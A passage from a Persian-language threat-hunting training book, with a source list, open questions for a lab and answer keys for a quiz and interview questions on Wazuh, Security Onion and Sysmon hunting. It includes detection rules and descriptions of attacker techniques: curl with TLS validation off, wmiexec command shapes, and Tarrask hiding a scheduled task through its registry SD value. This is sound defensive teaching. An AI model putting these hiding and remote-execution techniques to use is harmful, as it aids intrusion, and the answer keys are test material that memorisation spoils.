| ‏documentation.wazuh.com، «Wazuh archives» (4.4 تا 4.9) و انجمن Wazuh | ‏`logall_json`، ‏`archives: enabled: true` در Filebeat، index pattern ‏`wazuh-archives-*` با time field ‏`timestamp`، مشکل index نشدن archives بعد از upgrade 4.12 به 4.13 |
| انجمن Wazuh، Dev Tools و mapping | ‏Dev Tools ‏indexer زیر Indexer management؛ گزارش mapping ناهمسان بین index‌های روزانه در 4.14.3 |
| ‏docs.securityonion.net، Dashboards ‏2.4 و release notes | ‏OQL، `groupby` با چند field و چند segment، `-sankey`، `sortby`. ‏2.4.211 آخرین 2.4، EOL در 1 اکتبر 2026. وبلاگ SO : 3.4.0 در 2 نوامبر 2026 |
| ‏learn.microsoft.com، Sysmon و منبع ثانویه | ‏Sysmon به‌عنوان قابلیت اختیاری ویندوز؛ 15.22 از منبع ثانویه |
| ‏L2-05 همین کتاب | ‏RITA ‏v5.1.2، وزن‌ها و تله‌ی internal_subnets، مسیر Zeek در so01 |
| ‏L1-07 همین کتاب، به نقل از Microsoft Learn | ‏field‌های اضافه‌ی 4698 از Windows 10 1903 |

از حافظه، بدون جست‌وجوی این نوبت : گزارش Microsoft درباره‌ی Tarrask ‏(آوریل 2022)، Hunting Maturity Model و Hunting Loop از Sqrrl، TaHiTI، رفتار composite و terms در OpenSearch، و معنی event‌های TaskScheduler/Operational. همه را در بخش 10.4 آورده‌ام.

### 10.4 موارد نامطمئن برای تأیید در lab

1. نام دقیق منوها در Wazuh dashboard ‏4.14 : Dashboards Management برای index pattern، Indexer management برای Dev Tools، و Visualize.
2. نام field‌های TaskScheduler/Operational در Wazuh : `data.win.eventdata.taskName` و field‌های event‌های 100، 102، 129، 200، 201. تعداد event در هر اجرای task (فرض این فصل : حدود پنج).
3. ‏ID ‏rule داخلی Wazuh برای 4698 ‏(60228، از L1-07) و برای 4699 و 4720. rule‌های 103132 و 103136 روی 60103 و یک ID فرضی بنا شده‌اند؛ با `wazuh-logtest` چک کن.
4. شکل command line ای که Task Scheduler برای action ‏`.cmd` می‌سازد (`cmd.exe /c "<path>"` یا شکل دیگر).
5. ‏`OriginalFileName` نسخه‌ی داخلی `curl.exe` ویندوز (فرض : `curl.exe`) و این‌که `AdFind.exe` اصلاً OriginalFileName دارد.
6. این‌که sysmon-modular برای `curl.exe` روی WS02 ‏Sysmon 22 و Sysmon 3 می‌نویسد، و برای `conhost.exe` ‏Sysmon 1.
7. شکل `queryResults` در Sysmon 22 برای یک رکورد A.
8. رفتار `RpcCallClientLocality` در 4698 و این‌که برای task راه دور مقدار متفاوتی دارد.
9. ‏mapping همه‌ی field‌های `data.win.eventdata.*` در `wazuh-archives-*` به keyword (لازم برای terms و composite). با `_mapping/field` چک کن.
10. ‏CIDR در query ‏Hunt ‏SO (`source.ip:"10.10.10.0/24"`) و نام field‌های `ssl.server_name` و `dns.query.name` در 2.4.211.
11. این‌که `schtasks.exe /s` و `Invoke-CimMethod` با DCOM بعد از باز کردن گروه‌های firewall «Windows Management Instrumentation (WMI)» و «Remote Scheduled Tasks Management» روی Windows 11 24H2 بدون تنظیم دیگری کار می‌کنند. نام دقیق این دو گروه در نسخه‌ی انگلیسی ویندوز.
12. ماندگاری کاربر `hunt_ro` ساخته‌شده با API امنیتی بعد از اجرای ابزار password یا securityadmin در Wazuh.
13. رفتار `ism_template` روی index‌های archives که از قبل ساخته شده‌اند.
14. ردیف‌های «خ» جدول بخش 4.3 (تونل SSH معکوس و جزئیات روز 3 به بعد) که فقط از خلاصه‌ی صفحه آمده‌اند. همچنین فهرست ID‌های ATT&CK گزارش.
15. ‏tactic ‏T1574.001، T1036.003، T1036.004 و T1070.004 بعد از تقسیم Defense Evasion در v19.
16. ‏Sysmon 15.22 به‌عنوان آخرین نسخه (منبع ثانویه).
17. جزئیات Tarrask : نام دقیق مقدار `SD`، نیاز به SYSTEM، و این‌که Windows 11 24H2 هنوز همان رفتار را دارد.
18. ‏cardinality تقریبی در OpenSearch و آستانه‌ی دقت پیش‌فرض (`precision_threshold` ‏3000).
19. فاصله‌ی poll ‏chrony در lab ‏(1024 ثانیه در نمونه). بسته به config و پایداری می‌تواند کوتاه‌تر باشد.
20. ‏event‌های MsiInstaller ‏(11707 و 1033) برای تأیید نصب MSI.
21. این‌که audit «Detailed File Share» ‏(5145) روی DC01 در BASE-03 روشن شده.
22. پرچم `HighestAvailable` در 4698 وقتی task با `schtasks /ru SYSTEM /rl HIGHEST` ساخته می‌شود.

## پاسخ‌نامه‌ی آزمون

**پاسخ 1 : ج.**
الف investigation است، چون از alert شروع شده. ب ‏IOC sweep است. د گزارش‌گیری است.
ج فرضیه، داده و معیار دارد، بدون alert.

**پاسخ 2 : ج.**
سه نوع PEAK : hypothesis-driven، baseline (exploratory data analysis) و model-assisted ‏(M-ATH).
‏IOC sweep در HMM1 است، نه یک نوع PEAK.

**پاسخ 3.**
‏Actor : هر implant با C2 روی HTTP یا HTTPS.
‏Behavior : ‏T1071.001 و T1573، تماس منظم.
‏Location : همه‌ی host‌های 10.10.10.0/24.
‏Evidence : جفت مبدأ، مقصد و پورت در Zeek conn با MAD کوچک نسبت به median، اندازه‌ی ثابت، پوشش شبانه‌روزی و prevalence کم مقصد.

**پاسخ 4.**
‏junior بر اساس volume مرتب کرد. 474 عدد کوچکی نیست، پس جفت در میانه افتاد.
عدد درست برای persistence ‏prevalence است : روی چند host دیده شده. این جفت روی 1 از 2 workstation بود.
بینش 6.2.

**پاسخ 5.**
نه کاملاً. alerts فقط event‌هایی است که rule نهایی‌شان level 3 یا بیشتر است.
مثال : rule ‏61618 هر Sysmon 1 با image ‏svchost.exe را زودتر می‌گیرد و فرزندش 61619 برای parent ‏services.exe آن را level 0 می‌کند. پس `services.exe → svchost.exe`، رایج‌ترین جفت ویندوز، در alerts نیست.
نتیجه‌ی stack جهت‌دار است. hunt را روی `wazuh-archives-*` ببر یا محدودیت را صریح بنویس.
بینش 6.1.

**پاسخ 6.**

```text
agent.name:WS02 and data.win.system.eventID:4698 and not data.win.eventdata.subjectUserName:*$
```

‏wildcard در انتها روی keyword کار می‌کند. اگر dashboard تو leading wildcard را بسته باشد، این مورد مشکلی ندارد چون wildcard در انتهاست.

**پاسخ 7.**

```text
event.dataset:conn AND source.ip:"10.10.10.0/24" AND NOT destination.ip:"10.10.10.0/24" | groupby source.ip destination.ip destination.port
```

**پاسخ 8.**
همان درخواست بخش 3.4 گام 2 : فیلتر providerName ‏Sysmon، eventID ‏1، `agent.name` در WS01 و WS02 و بازه‌ی زمانی؛ composite با دو source ‏`parentImage` و `image` و sub-aggregation ‏`cardinality` روی `agent.name`.
چرا composite : همه‌ی ترکیب‌ها را دقیق و صفحه‌به‌صفحه برمی‌گرداند. terms فقط پرتکرارهای هر shard را می‌آورد و برای دم دقیق نیست. مرتب‌سازی را بیرون انجام بده.

**پاسخ 9.**
هر سه از این‌ها کافی است :
- ‏`Author` یک کاربر عادی ‏(s.rahimi) با نام task شبیه Google Update. task‌های Google با نصب‌کننده ساخته می‌شوند.
- ‏action یک `.vbs` در `C:\Users\Public\Libraries`، پوشه‌ای که همه حق نوشتن دارند. Google Update یک exe امضاشده در Program Files است.
- دو trigger : هر logon و هر 5 دقیقه. برای update زیاد است؛ برای persistence و beacon مناسب است.
- زمان ساخت 22:41، بیرون از ساعت کاری. فقط یک نشانه، نه شاهد.

**پاسخ 10.**
اول ردیف دوم : 10.10.10.21 به 10.10.99.5:8443. مقصد در attacker segment، prevalence ‏1، فاصله‌ی منظم 300 ثانیه با jitter حدود 11%، اندازه‌ی ثابت.
ردیف اول FP تقریباً قطعی است : NTP به DC01، 48 بایت، 1024 ثانیه، چهار host. با allowlist مستند.
ردیف سوم : agent ‏Wazuh روی DC01 به manager روی 1514. اتصال طولانی پایدار است و تعداد اتصالش کم؛ beacon نیست. اسکریپت به‌طور پیش‌فرض آن را با min_conns ‏24 رد می‌کند.
بینش 6.3.

**پاسخ 11 : ب.**
هر shard چند مقدار برتر خودش را برمی‌گرداند و node هماهنگ‌کننده آن‌ها را ادغام می‌کند. مقدار نادری که در هیچ shard جزو برترها نبود، گم می‌شود یا تعدادش ناقص است.

**پاسخ 12.**
‏Tarrask ‏(گزارش Microsoft، 2022) با دسترسی SYSTEM مقدار `SD` را از کلید task در `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Schedule\TaskCache\Tree` پاک می‌کرد. task اجرا می‌شد ولی در `schtasks /query` و Task Scheduler دیده نمی‌شد.
‏inventory این فصل سه منبع را می‌خواند : API، فایل‌های `C:\Windows\System32\Tasks` و کلیدهای Tree. ستون‌های `InApi`، `InFile`، `InReg` و `SdPresent` ناهمخوانی را نشان می‌دهند.

**پاسخ 13.**
نام کاربر در `C:\Users\<name>`، SID، GUID، شماره‌ی نسخه، و حروف بزرگ و کوچک. (نام فایل تصادفی در Temp هم قابل قبول است.)
خطر : اگر regex بیش از حد کلی باشد، مثلاً هر نام هشت‌حرفی را `<rand>` کند، فایل مهاجم با فایل مشروع در یک ردیف می‌افتد و دم ناپدید می‌شود.

**پاسخ 14 : ب.**

**پاسخ 15.**

```xml
<rule id="103110" level="8">
  <if_sid>61603, 61618</if_sid>
  <field name="win.eventdata.originalFileName" type="pcre2">(?i)^curl\.exe$</field>
  <field name="win.eventdata.commandLine" type="pcre2">(?i)\s(-k|--insecure|-[a-z]*k[a-z]*)(\s|$)</field>
  <description>L3-01 (H-2027-002): curl.exe with TLS validation disabled on $(win.system.computer): $(win.eventdata.commandLine)</description>
  <mitre>
    <id>T1105</id>
  </mitre>
</rule>
```

‏regex باید `-sk` را هم بگیرد، چون switch‌های کوتاه با هم می‌آیند. نسخه‌ی فایل rule‌ها همین منطق را دارد. نام field‌ها با حرف اول کوچک (L1-02).

**پاسخ 16.**
‏MAD میانه‌ی قدر مطلق فاصله از median است. outlier‌ها روی آن اثر کمی دارند.
مثال : 473 فاصله‌ی حدود 900 ثانیه و یک فاصله‌ی 1800 ثانیه به خاطر خاموشی. انحراف معیار با همان یک فاصله بالا می‌رود و beacon نامنظم به نظر می‌رسد. MAD تقریباً تغییر نمی‌کند.

**پاسخ 17.**
«در Zeek و Sysmon، در بازه‌ی 15 تا 22 مارس، هیچ اجرای `ssh.exe` روی Windows و هیچ SSH خروجی از LAN نبود. با اجرای `ssh.exe -V` ثابت کردم query اجرای ssh را می‌بیند، پس برای این بخش اطمینان بالاست. RMM ‏portable بدون service را با داده‌ی فعلی نمی‌بینم؛ آن یک gap است و یک ticket دارد. پس : برای آنچه بررسی شد، شاهدی نبود؛ برای آنچه نمی‌بینیم، نمی‌دانیم.»
آنچه سنجیده می‌شود : آزمون پوشش، سطح اطمینان جدا، و نگفتن «سالمیم». بینش 6.5.

**پاسخ 18.**
تغییرش نمی‌دهم. hash فایل، زمان‌ها، XML ‏task و query‌ها را ثبت می‌کنم. یک یادداشت تحویل به IR می‌نویسم با «چه چیزی پیدا شد، چه چیزی دست‌نخورده است، چه سؤالی باز است». containment تصمیم IR است، چون ممکن است مهاجم روی host‌های دیگر هم باشد و پاک کردن یک task او را خبر کند.
بینش 6.6.

**پاسخ 19.**
گام‌ها :
- ‏4624 روی WS02 در 02:19 : `logonType` ‏3 از 10.10.10.21 با کدام حساب؟ اگر helpdesk.03 است، زنجیره از WS01 به WS02 ثابت می‌شود.
- ‏epoch در نام فایل (`1805762340`) را به زمان تبدیل کن؛ باید همان ثانیه‌ی اجرا باشد. شکل wmiexec است.
- آیا helpdesk.03 ساعت 02:10 شیفت دارد؟ logon او روی WS01 از کجا آمد (4624، نوع، IP)؟
- بقیه‌ی host‌ها : همان شکل `ADMIN$\__` در Sysmon 1 در کل محیط، از 02:00 به بعد.
‏verdict محتمل : true positive. discovery با ترتیب شناخته‌شده و بلافاصله اجرای راه دور با شکل Impacket، ساعت 02:10، با حساب helpdesk.
این دیگر hunt نیست : یک حادثه‌ی فعال است. همان لحظه به IR ‏escalate کن (L2-01)، با یادداشت تحویل. scoping کار IR است.

**پاسخ 20.**
برنامه :
1. روز 1 صبح : گزارش را برای رفتار بخوان. جدول رفتار، ATT&CK، داده‌ی لازم، وضعیت داده در محیط مشتری.
2. روز 1 ظهر : data readiness. retention، کامل بودن، کدام host‌ها Sysmon یا EDR دارند. gap‌ها را همین‌جا ثبت کن.
3. روز 1 بعدازظهر تا روز 2 ظهر : 4 تا 6 فرضیه با ABLE فقط برای رفتارهایی که داده دارند. برای هر hunt منفی یک آزمون پوشش.
4. روز 2 بعدازظهر : detection برای الگوهای دقیق، با آزمون. خلاصه‌ی مدیریتی.
تحویل :
- خلاصه‌ی یک‌صفحه‌ای با پاسخ، سطح اطمینان هر بخش و gap‌ها.
- ‏hunt record هر فرضیه.
- ‏detection‌های تازه، یا فهرست detection‌های موجود که آزموده شدند.
- فهرست gap‌ها با پیشنهاد.
- اگر یافته‌ی فعال بود : توقف hunt و تحویل فوری به IR، نه منتظر ماندن تا آخر روز 2.
چیزی که تحویل نمی‌دهی : جمله‌ی «شما آلوده نیستید».

## پاسخ‌نامه‌ی مصاحبه

### پاسخ 1 ‏[L1] : threat hunting در برابر triage

پاسخ نمونه :
- ‏triage از یک alert شروع می‌کند و می‌پرسد «این درست است؟».
- ‏hunting بدون alert، از یک فرضیه شروع می‌کند : «اگر مهاجمی X کرده بود، کجا و چطور دیده می‌شد؟».
- ‏hunting فرض می‌کند مهاجم از detection‌های فعلی رد شده.
- خروجی hunt : یافته، gap داده، detection تازه، یا نتیجه‌ی منفی مستند.

آنچه سنجیده می‌شود : این‌که hunting را با «گشتن در SIEM» یا sweep ‏IOC یکی نمی‌دانی.
پاسخ ضعیف : «hunting یعنی دنبال تهدید گشتن.» هیچ چیز را از triage جدا نمی‌کند و روش ندارد.
سؤال بعدی محتمل : «sweep ‏IOC ‏hunt است؟» پاسخ کوتاه : نه به معنای دقیق. سطح HMM1 است، مفید و سریع، ولی فقط چیزی را می‌گیرد که مهاجم عوض نکرده.

### پاسخ 2 ‏[L1] : فرضیه‌ی خوب

پاسخ نمونه :
- قابل رد است.
- رفتار مشخص دارد، با ID ‏ATT&CK.
- جا و داده‌ی مشخص دارد.
- مثال : «اگر روی workstation‌ها persistence با scheduled task باشد، task ای با prevalence 1، ثبت‌شده بعد از تاریخ X، با action در مسیر قابل نوشتن پیدا می‌شود.»
- با ABLE می‌نویسم : Actor، Behavior، Location، Evidence.

آنچه سنجیده می‌شود : توان تبدیل یک نگرانی مبهم به یک آزمون.
پاسخ ضعیف : «فرضیه این است که شاید مهاجم داخل شبکه باشد.» قابل آزمون نیست.
سؤال بعدی محتمل : «اگر داده‌ی Evidence را نداشتی؟» پاسخ کوتاه : فرضیه آماده نیست. نبود داده را به‌عنوان gap ثبت می‌کنم و درخواست داده می‌دهم.

### پاسخ 3 ‏[L2] : یک hunt از lab خودت

پاسخ نمونه (از بخش 3) :
- فرضیه : persistence با scheduled task روی workstation‌ها، بعد از ساخت lab.
- داده : inventory زنده از API، فایل و registry روی سه host، به‌علاوه‌ی 4698 و TaskScheduler 200 در archives ‏Wazuh که قبلش روشن کردم.
- روش : stacking در peer group ‏workstation با normalization و baseline زمانی.
- نتیجه : یک task با نام شبیه Edge، SYSTEM، هر 15 دقیقه، script در ProgramData. سه hunt مستقل به همان رسیدند.
- ‏Act : سه rule تازه، تحویل به IR، یک gap ‏(C2 از FW01 دیده نمی‌شود).
- چیزی که یاد گرفتم : alerts ‏Wazuh برای stacking جهت‌دار است.

آنچه سنجیده می‌شود : تجربه‌ی واقعی، روش، و صداقت درباره‌ی محدودیت.
پاسخ ضعیف : فقط ابزار را نام بردن («Wazuh و SO داشتم و query زدم») بدون فرضیه، داده و نتیجه.
سؤال بعدی محتمل : «از کجا می‌دانستی چیزی برای پیدا کردن هست؟» پاسخ کوتاه : خودم کاشتم، پس جواب را می‌دانستم؛ برای همین تمرین کور را هم با یک همکار انجام دادم. ارزش تمرین در روش و پوشش بود.

### پاسخ 4 ‏[L2] : stacking و حدودش

پاسخ نمونه :
- شمردن یک ویژگی روی یک population و نگاه کردن به کم‌تکرارها.
- شکست‌ها : population کوچک (1 از 2 معنی ندارد)، population ناهمگن (DC کنار workstation)، مهاجم در سر نمودار (LOLBin‌ها، نام شبیه vendor)، normalization غلط، و داده‌ی ناقص (alerts به‌جای event خام).
- راه مقابله : peer group، ترکیب field‌ها، baseline زمانی، و «دم معکوس» برای چیزی که روی همه هست جز یکی.

آنچه سنجیده می‌شود : این‌که می‌دانی نادر یعنی مشکوک نیست و رایج یعنی سالم نیست.
پاسخ ضعیف : «چیزهای نادر را پیدا می‌کنی، آن‌ها مخرب‌اند.» هم دم پر از admin است، هم مهاجم در سر پنهان می‌شود.
سؤال بعدی محتمل : «prevalence یا volume؟» پاسخ کوتاه : برای persistence و ابزار ‏prevalence؛ برای beacon و brute force ‏volume و نظم.

### پاسخ 5 ‏[L2] : task با نام Microsoft روی یک host

پاسخ نمونه :
- ‏action : فایل چیست، کجاست، امضا دارد؟ script در ProgramData یا Users یعنی اولویت.
- ‏principal و trigger : SYSTEM؟ هر چند دقیقه؟
- سازنده : 4698، `subjectUserName` و `subjectLogonId`، و از آن 4624 همان session.
- زمان : `FileCreatedUtc` فایل XML در برابر `RegDate`. اگر نمی‌خوانند، یکی دستکاری شده.
- ‏Author را باور نمی‌کنم؛ هر کسی تعیینش می‌کند.
- رفتار بعدی : Sysmon 1 با parent ‏svchost ‏Schedule، و شبکه.

آنچه سنجیده می‌شود : ترتیب درست و بی‌اعتمادی به field‌های قابل جعل.
پاسخ ضعیف : «نام task را در Google جست‌وجو می‌کنم.» نام را مهاجم انتخاب کرده.
سؤال بعدی محتمل : «اگر task در Get-ScheduledTask نبود ولی اجرا می‌شد؟» پاسخ کوتاه : الگوی Tarrask؛ کلید Tree در registry و مقدار SD را چک می‌کنم.

### پاسخ 6 ‏[L2] : hunt بدون نتیجه

پاسخ نمونه :
- بستگی دارد. «نتیجه نداد» تنها وقتی خبر خوبی است که ثابت کرده باشم query رفتار را می‌دید.
- آزمون پوشش : رفتار را در محیط تست می‌سازم و می‌بینم query آن را می‌گیرد.
- سطح اطمینان را جدا برای هر بخش فرضیه می‌گویم و gap‌ها را می‌نویسم.
- ‏hunt منفی مستند قابل دفاع است و تکرار نمی‌شود.

آنچه سنجیده می‌شود : پاسخ بدیهی («بله، یعنی سالمیم») غلط است. مصاحبه‌کننده دنبال آزمون پوشش و سطح اطمینان است.
پاسخ ضعیف : «بله، یعنی تهدیدی نیست.» ممکن است داده نبوده باشد.
سؤال بعدی محتمل : «در محیط مشتری آزمون پوشش را چطور می‌کنی؟» پاسخ کوتاه : روی یک host تست با اجازه‌ی کتبی، Atomic Red Team برای همان تکنیک، و چک این‌که telemetry به SIEM رسید.

### پاسخ 7 ‏[L2] : گزارش intel بدون IOC

پاسخ نمونه :
- گزارش را برای رفتار می‌خوانم : ابزار، command line، parent و child، ترتیب.
- هر رفتار را به ATT&CK و به داده‌ی لازم map می‌کنم.
- وضعیت داده‌ی محیط خودم را برای هر رفتار چک می‌کنم.
- فرضیه فقط برای رفتارهایی که داده دارند؛ بقیه gap.
- ‏query را روی شکل رفتار می‌نویسم، نه روی نام فایل یا دامنه. مثلاً `cmd.exe /Q /c ... \\127.0.0.1\ADMIN$\__` با parent ‏WmiPrvSE.
- خروجی : یافته‌ها، detection‌ها، gap‌ها، و خلاصه با سطح اطمینان.

آنچه سنجیده می‌شود : کار در بالای Pyramid of Pain.
پاسخ ضعیف : «IOC‌ها را در SIEM می‌گردم و اگر چیزی نبود، گزارش می‌دهم سالمیم.»
سؤال بعدی محتمل : «اگر گزارش فقط IOC داشت و رفتار نداشت؟» پاسخ کوتاه : sweep را انجام می‌دهم و صریح می‌گویم که فقط sweep است؛ برای رفتار از ATT&CK و گزارش‌های دیگر همان گروه استفاده می‌کنم.

### پاسخ 8 ‏[L3] : اولین hunt در مشتری تازه

پاسخ نمونه :
- اول crown jewels : از مدیر می‌پرسم کدام سیستم متوقف شود کسب‌وکار می‌خوابد.
- بعد داده : چه چیزی واقعاً جمع می‌شود و چقدر عقب می‌رود.
- بعد تهدید مرتبط : صنعت مشتری، گزارش‌های اخیر، حادثه‌های قبلی خودش.
- اولین hunt را جایی انتخاب می‌کنم که این سه هم‌پوشانی دارند و داده خوب است : معمولاً persistence روی سرورهای حساس یا حساب‌های Tier 0.
- ‏hunt اول کوتاه و قابل نمایش است، تا اعتماد بسازد.

آنچه سنجیده می‌شود : اولویت‌بندی بر پایه‌ی ریسک و داده، نه سلیقه.
پاسخ ضعیف : «از ATT&CK شروع می‌کنم و تکنیک به تکنیک جلو می‌روم.» بی‌اولویت و بی‌پایان.
سؤال بعدی محتمل : «اگر داده تقریباً هیچ نبود؟» پاسخ کوتاه : اولین خروجی یک گزارش gap و یک collection زنده‌ی محدود (مثلاً Velociraptor روی سرورهای حساس، L3-04) است، نه hunt روی SIEM خالی.

### پاسخ 9 ‏[L3] : beacon در 5,000 host با proxy

پاسخ نمونه :
- داده : log ‏proxy (مبدأ، مقصد، زمان، بایت، UA) و DNS. اگر NSM هست، Zeek conn.
- ‏pre-filter : حذف مقصدهایی که بیش از درصد مشخصی از host‌ها به آن‌ها وصل‌اند (CDN، update) با prevalence، نه با allowlist دستی.
- مدل : برای هر جفت مبدأ و مقصد، median و MAD فاصله، ثبات اندازه، پوشش ساعتی، و حداقل تعداد اتصال. پنجره‌ی حداقل 24 تا 48 ساعت.
- ‏context : سن دامنه، category ‏proxy، UA نادر، certificate.
- خروجی : فهرست اولویت‌دار برای انسان، نه alert مستقیم.
- مقیاس : محاسبه بیرون از SIEM (اسکریپت، RITA، یا notebook) روی export روزانه.
- خودکارسازی : یک analytic شبانه که فقط جفت‌های تازه و پرامتیاز را به SIEM بفرستد.

آنچه سنجیده می‌شود : طراحی با prevalence و FP‌ها، نه فقط فرمول.
پاسخ ضعیف : «یک rule می‌نویسم که اگر یک host هر 60 ثانیه به جایی وصل شد، alert بدهد.» jitter، FP و حجم را نادیده می‌گیرد.
سؤال بعدی محتمل : «با jitter ‏50% چه؟» پاسخ کوتاه : نظم کم می‌شود ولی پوشش شبانه‌روزی، اندازه‌ی ثابت و prevalence کم هنوز هست؛ وزن آن‌ها را بالا می‌برم و پنجره را بلندتر می‌کنم.

### پاسخ 10 ‏[L3] : ارزش برنامه‌ی hunting

پاسخ نمونه :
- تعداد hunt متریک خوبی نیست؛ تشویق به hunt سطحی می‌کند.
- متریک‌های مفید : تعداد detection تازه‌ی ماندگار در production که از hunt آمده، تعداد gap داده‌ی بسته‌شده، درصد تکنیک‌های اولویت‌دار که حداقل یک بار hunt و آزمون شده‌اند، و یافته‌هایی که حادثه را زودتر کشف کردند.
- کیفی : کیفیت hunt record‌ها و این‌که hunt‌ها تکرارپذیرند.

آنچه سنجیده می‌شود : پاسخ بدیهی («تعداد hunt و تعداد یافته») ناقص است. تعداد یافته به وضعیت محیط بستگی دارد، نه به کیفیت تیم.
پاسخ ضعیف : «اگر hunt چیزی پیدا نکند، بی‌ارزش است.»
سؤال بعدی محتمل : «به مدیر مالی چطور توضیح می‌دهی؟» پاسخ کوتاه : هر hunt یا یک ریسک را بسته (detection) یا یک کوری را نشان داده (gap)؛ هر دو را با ریسک کسب‌وکار وصل می‌کنم.

### پاسخ 11 ‏[L3] : hunt به detection

پاسخ نمونه :
- اگر الگو روی یک event دقیق است و حجمش کم : rule ‏real-time.
- اگر به آمار چند روزه یا مقایسه با baseline نیاز دارد : analytic زمان‌بندی‌شده که خروجی‌اش به SIEM می‌رود.
- اگر برای triage مفید است ولی دقیق نیست : dashboard یا saved search.
- اگر هیچ‌کدام : hunt دوره‌ای، با دلیل.
- قبل از production : اجرا روی 7 تا 30 روز گذشته برای FP و حجم، و آزمون مثبت.
- پایداری : اگر مهاجم نام یا مسیر را عوض کند، rule هنوز می‌گیرد؟

آنچه سنجیده می‌شود : این‌که detection را با شکل شاهد تطبیق می‌دهی و به صف Tier 1 احترام می‌گذاری.
پاسخ ضعیف : «هر hunt موفق را rule می‌کنم.»
سؤال بعدی محتمل : «یک مثال از الگویی که rule نمی‌شود؟» پاسخ کوتاه : نظم beacon یا «جفت parent و child نادر»؛ هیچ‌کدام روی یک event تشخیص داده نمی‌شوند.

### پاسخ 12 ‏[L3] : SIEM فقط alert نگه می‌دارد

پاسخ نمونه :
- اول محدودیت را صریح در scope می‌نویسم : hunt روی alerts یک نمونه‌ی جهت‌دار است.
- گزینه‌ها : روشن کردن archives برای پنجره‌ی hunt با retention کوتاه؛ collection زنده با Velociraptor یا EDR؛ export مستقیم از منبع (Sysmon و Security روی host، Zeek).
- ‏trade-off‌ها : هزینه‌ی دیسک (در طراحی L3-08 چهار تا پنج برابر)، داده‌ی شخصی بیشتر، زمان لازم برای جمع شدن baseline، و بار روی indexer.
- تصمیم با مالک داده و در قرارداد.

آنچه سنجیده می‌شود : پاسخ بدیهی («همان alerts را stack می‌کنم») ناقص است؛ سوگیری را نمی‌بیند.
پاسخ ضعیف : «alerts کافی است چون rule‌های ما همه چیز را می‌گیرند.»
سؤال بعدی محتمل : «اگر archives را روشن کنی، از امروز داده داری. hunt را برای گذشته چطور؟» پاسخ کوتاه : از artifact‌های host (task، service، Prefetch، Amcache، L2-02) با collection زنده؛ archives فقط آینده را پوشش می‌دهد.

### پاسخ 13 ‏[L3] : C2 فعال وسط hunt

پاسخ نمونه :
- ‏hunt را همان‌جا متوقف و به IR ‏escalate می‌کنم، با یادداشت تحویل.
- هیچ تغییری روی host نمی‌دهم، و کاری نمی‌کنم که مهاجم را خبر کند (مثلاً block ناگهانی یک دامنه بدون تصمیم IR).
- شاهد را نگه می‌دارم : query‌ها، export‌ها، hash‌ها.
- سؤال‌های باز را می‌نویسم : کدام حساب، از کی، host‌های دیگر؟
- اگر IR بخواهد، در scoping کمک می‌کنم : همان query روی کل محیط.
- تصمیم containment در برابر observe با IR است (L2-01).

آنچه سنجیده می‌شود : مرز نقش، و نگه داشتن evidence.
پاسخ ضعیف : «فوراً host را ایزوله می‌کنم و task را پاک می‌کنم.» ممکن است بقیه‌ی host‌های آلوده را از دست بدهی.
سؤال بعدی محتمل : «اگر داده‌ی حساس در حال خروج باشد؟» پاسخ کوتاه : آن‌وقت containment فوری ممکن است درست باشد، ولی باز تصمیم IR و مالک کسب‌وکار است و من شواهد و ریسک را سریع به آن‌ها می‌دهم.

### پاسخ 14 ‏[L2] : FP و BTP در hunting

پاسخ نمونه :
- ‏false positive : رفتاری که query برگرداند ولی اصلاً آن چیزی نیست که فرضیه می‌گفت. مثال : NTP در مدل beacon. شکل beacon دارد ولی C2 نیست.
- ‏benign true positive : رفتار واقعاً همان است که فرضیه می‌گفت، ولی مجاز است. مثال : انفجار discovery ‏it.admin برای ticket ‏T-2081؛ واقعاً discovery بود، ولی کار مجاز.
- هر دو را با شاهد مستند می‌کنم : allowlist با دلیل برای FP، و change ticket یا مالک برای BTP.

آنچه سنجیده می‌شود : دقت در زبان verdict، که در صف و در گزارش اثر دارد (L1-01).
پاسخ ضعیف : «هر دو یعنی بی‌خطر.» برای tuning فرق دارند : FP یعنی منطق query را اصلاح کن؛ BTP یعنی context اضافه کن.
سؤال بعدی محتمل : «BTP‌های تکراری را چطور مدیریت می‌کنی؟» پاسخ کوتاه : allowlist بر پایه‌ی حساب و context با تاریخ انقضا، یا level پایین‌تر برای admin‌های شناخته‌شده، نه حذف کامل rule.
